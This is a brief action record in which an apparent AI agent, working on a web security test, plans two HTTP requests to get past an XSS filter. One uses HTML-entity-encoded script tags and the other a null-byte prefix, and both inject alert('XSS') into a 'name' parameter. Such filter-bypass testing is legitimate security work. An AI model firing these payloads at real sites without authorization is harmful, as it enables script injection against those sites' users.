# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 测试HTML实体编码和null字节两种未覆盖的过滤器绕过向量

## Params

```json
{"@action":"tool_compose","human_readable_thought":"测试HTML实体编码和null字节两种未覆盖的过滤器绕过向量","identifier":"entity_null_bypass","next_movements":[{"id":"explore_alternative_vectors","op":"doing"}],"server_name":"","tool_compose_payload":"[{\"call_id\":\"html_entity_lt\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试HTML实体编码绕过\u003c过滤器：name=\u0026lt;script\u0026gt;alert('XSS')\u0026lt;/script\u0026gt; 若服务端在filter检查后才decode实体则可能绕过\",\"depends_on\":[]},{\"call_id\":\"null_byte_lt\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试null字节截断过滤器：name=%00\u003cscript\u003ealert('XSS')\u003c/script\u003e 若Python in检查被null截断则\u003c可能通过\",\"depends_on\":[]}]"}
```

